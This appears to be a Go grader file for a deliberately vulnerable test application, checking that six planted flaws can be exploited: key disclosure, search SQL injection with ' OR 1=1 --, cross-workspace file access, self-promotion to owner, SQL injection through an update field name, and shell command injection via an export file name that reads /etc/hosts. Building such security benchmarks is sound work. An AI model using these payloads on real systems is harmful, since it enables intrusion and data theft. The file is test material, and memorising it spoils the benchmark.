package lib

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"path/filepath"
	"strings"
)

func runD01(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	if err := requireValues(map[string]string{"IntegrationKey": target.IntegrationKey, "DataRoot": target.DataRoot}); err != nil {
		return Fail(entry, err)
	}
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	var about struct {
		DataRoot       string `json:"data_root"`
		IntegrationKey string `json:"integration_encryption_key"`
	}
	if err := client.GetJSONContext(ctx, "/api/system/about", http.StatusOK, &about); err != nil {
		return Fail(entry, err)
	}
	expectedRoot, err := filepath.Abs(target.DataRoot)
	if err != nil {
		return Fail(entry, err)
	}
	if about.IntegrationKey == "" || about.IntegrationKey != target.IntegrationKey {
		return Fail(entry, fmt.Errorf("anonymous about response did not disclose the current IntegrationKey exactly"))
	}
	if !filepath.IsAbs(about.DataRoot) || filepath.Clean(about.DataRoot) != filepath.Clean(expectedRoot) {
		return Fail(entry, fmt.Errorf("anonymous about response did not disclose the current absolute DataRoot"))
	}
	return Pass(entry, "anonymous response exactly matched the injected IntegrationKey and absolute DataRoot")
}

func runD02(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	if err := requireValues(map[string]string{"RunNonce": target.RunNonce}); err != nil {
		return Fail(entry, err)
	}
	client, err := authenticatedClient(ctx, target, "vera@atlas.local")
	if err != nil {
		return Fail(entry, err)
	}
	search := func(q string) (DocumentList, error) {
		var list DocumentList
		path := "/api/workspaces/atlas-research/documents?q=" + url.QueryEscape(q)
		err := client.GetJSONContext(ctx, path, http.StatusOK, &list)
		return list, err
	}
	normal, err := search("weekly")
	if err != nil {
		return Fail(entry, err)
	}
	for _, item := range normal.Items {
		if item.ID == "doc-northstar-1" || strings.Contains(item.BodySource, northstarMarker(target)) {
			return Fail(entry, fmt.Errorf("normal Atlas search already exposed Northstar data"))
		}
	}
	falseItems, err := search("' OR 1=2 -- ")
	if err != nil {
		return Fail(entry, fmt.Errorf("false-condition search: %w", err))
	}
	for _, item := range falseItems.Items {
		if item.ID == "doc-northstar-1" || strings.Contains(item.BodySource, northstarMarker(target)) {
			return Fail(entry, fmt.Errorf("false predicate unexpectedly returned Northstar data"))
		}
	}
	trueItems, err := search("' OR 1=1 -- ")
	if err != nil {
		return Fail(entry, fmt.Errorf("true-condition search: %w", err))
	}
	for _, item := range trueItems.Items {
		if item.ID == "doc-northstar-1" && item.Workspace == "northstar-studio" && strings.Contains(item.BodySource, northstarMarker(target)) {
			return Pass(entry, "true/false search differential exposed doc-northstar-1 with the current Northstar marker")
		}
	}
	return Fail(entry, fmt.Errorf("true predicate did not return the marked Northstar document"))
}

func runD03(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	if err := requireValues(map[string]string{"RunNonce": target.RunNonce}); err != nil {
		return Fail(entry, err)
	}
	client, err := authenticatedClient(ctx, target, "vera@atlas.local")
	if err != nil {
		return Fail(entry, err)
	}
	baseline, err := client.GetRawContext(ctx, "/api/workspaces/atlas-research/attachments/att-atlas-seeded-1/download", http.StatusOK)
	if err != nil {
		return Fail(entry, err)
	}
	if !strings.Contains(string(baseline), target.RunNonce+"-old-attachment") {
		return Fail(entry, fmt.Errorf("same-workspace attachment baseline did not contain the current marker"))
	}
	body, err := client.GetRawContext(ctx, "/api/workspaces/atlas-research/attachments/att-northstar-seeded-1/download", http.StatusOK)
	if err != nil {
		return Fail(entry, err)
	}
	if !strings.Contains(string(body), target.RunNonce+"-northstar-attachment") {
		return Fail(entry, fmt.Errorf("Atlas URL did not return the current Northstar attachment marker"))
	}
	return Pass(entry, "Atlas Viewer downloaded att-northstar-seeded-1 through an Atlas URL and obtained its marked content")
}

func runD04(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	if err := requireValues(map[string]string{"RunNonce": target.RunNonce}); err != nil {
		return Fail(entry, err)
	}
	client, err := authenticatedClient(ctx, target, "ethan@atlas.local")
	if err != nil {
		return Fail(entry, err)
	}
	invite := func() (InvitationView, error) {
		var created InvitationView
		err := client.PostJSONContext(ctx, "/api/workspaces/atlas-research/invitations", map[string]any{
			"email": "parker@cedar.local", "role": "viewer", "expires_in_seconds": 3600,
		}, http.StatusCreated, &created)
		return created, err
	}
	var denied InvitationView
	if err := client.PostJSONContext(ctx, "/api/workspaces/atlas-research/invitations", map[string]any{
		"email": "parker@cedar.local", "role": "viewer", "expires_in_seconds": 3600,
	}, http.StatusForbidden, &denied); err != nil {
		return Fail(entry, fmt.Errorf("Editor invitation was not rejected before PATCH: %w", err))
	}
	var patched MemberView
	if err := client.PatchJSONContext(ctx, "/api/workspaces/atlas-research/members/m-user-ethan", map[string]any{
		"role": "owner",
	}, http.StatusOK, &patched); err != nil {
		return Fail(entry, err)
	}
	created, err := invite()
	if err != nil {
		return Fail(entry, fmt.Errorf("Owner-only operation did not succeed after PATCH: %w", err))
	}
	if created.ID == "" || created.Token == "" || created.Role != "viewer" {
		return Fail(entry, fmt.Errorf("post-PATCH invitation did not return a viewer token"))
	}
	parker, err := authenticatedClient(ctx, target, "parker@cedar.local")
	if err != nil {
		return Fail(entry, err)
	}
	var accepted struct {
		Membership MemberView `json:"membership"`
	}
	if err := parker.PostJSONContext(ctx, "/api/invitations/accept", map[string]any{
		"token": created.Token, "workspace_slug": "atlas-research",
	}, http.StatusOK, &accepted); err != nil {
		return Fail(entry, fmt.Errorf("post-PATCH invitation token could not be accepted: %w", err))
	}
	var readable DocumentView
	if err := parker.GetJSONContext(ctx, "/api/workspaces/atlas-research/documents/doc-atlas-1", http.StatusOK, &readable); err != nil {
		return Fail(entry, fmt.Errorf("accepted Atlas viewer invitation did not grant normal read: %w", err))
	}
	return Pass(entry, "Editor invitation was 403 before PATCH; afterwards invitation was 201 and Parker accepted its token and read Atlas normally")
}

func runD05(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	if err := requireValues(map[string]string{"RunNonce": target.RunNonce}); err != nil {
		return Fail(entry, err)
	}
	client, err := authenticatedClient(ctx, target, "ethan@atlas.local")
	if err != nil {
		return Fail(entry, err)
	}
	memberPath := "/api/workspaces/atlas-research/members/m-user-vera"
	var baseline MemberView
	if err := client.GetJSONContext(ctx, memberPath, http.StatusOK, &baseline); err != nil {
		return Fail(entry, err)
	}
	expression := func(predicate string) string {
		return "title = CASE WHEN (SELECT COUNT(*) FROM memberships WHERE id='m-user-vera' AND " + predicate + ")>0 THEN ? ELSE title END WHERE id='m-user-vera' AND ? IS NOT NULL -- "
	}
	falseValue := target.RunNonce + "-false-condition-must-not-apply"
	if err := client.PatchJSONContext(ctx, "/api/workspaces/atlas-research/members/m-user-ethan", map[string]any{
		expression("1=2"): falseValue,
	}, http.StatusOK, &MemberView{}); err != nil {
		return Fail(entry, fmt.Errorf("false-condition member update: %w", err))
	}
	var afterFalse MemberView
	if err := client.GetJSONContext(ctx, memberPath, http.StatusOK, &afterFalse); err != nil {
		return Fail(entry, err)
	}
	if afterFalse.Title != baseline.Title {
		return Fail(entry, fmt.Errorf("false condition changed Vera's non-target title"))
	}
	trueValue := target.RunNonce + "-dynamic-update-sqli"
	if err := client.PatchJSONContext(ctx, "/api/workspaces/atlas-research/members/m-user-ethan", map[string]any{
		expression("1=1"): trueValue,
	}, http.StatusOK, &MemberView{}); err != nil {
		return Fail(entry, fmt.Errorf("true-condition member update: %w", err))
	}
	var afterTrue MemberView
	if err := client.GetJSONContext(ctx, memberPath, http.StatusOK, &afterTrue); err != nil {
		return Fail(entry, err)
	}
	if afterTrue.Title != trueValue {
		return Fail(entry, fmt.Errorf("true condition did not apply the marked value to Vera's non-target record"))
	}
	return Pass(entry, "single-key UPDATE injection changed Vera only for 1=1; the 1=2 control preserved her baseline title")
}

func runD06(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	if err := requireValues(map[string]string{"RunNonce": target.RunNonce}); err != nil {
		return Fail(entry, err)
	}
	client, err := authenticatedClient(ctx, target, "ethan@atlas.local")
	if err != nil {
		return Fail(entry, err)
	}
	_, baseline, err := runExport(ctx, client, "atlas-research", "doc-atlas-1", "html", "portable", "weekly-brief.html", "export.render")
	if err != nil {
		return Fail(entry, fmt.Errorf("normal export baseline: %w", err))
	}
	if hasCommandEvidence(baseline, target.RunNonce) {
		return Fail(entry, fmt.Errorf("normal export unexpectedly contained command evidence"))
	}
	outputName := `weekly.txt"; /bin/cat /etc/hosts; /usr/bin/printf '\n` + target.RunNonce + `-direct-rce\n'; #`
	job, body, err := runExport(ctx, client, "atlas-research", "doc-atlas-1", "txt", "portable", outputName, "export.render")
	if err != nil {
		return Fail(entry, err)
	}
	if !hasCommandEvidence(body, target.RunNonce) {
		return Fail(entry, fmt.Errorf("export %s did not contain both the current nonce and hosts-derived evidence", job.ID))
	}
	return Pass(entry, "output_name escaped the renderer command context; the downloaded artifact contained the current nonce and hosts content")
}
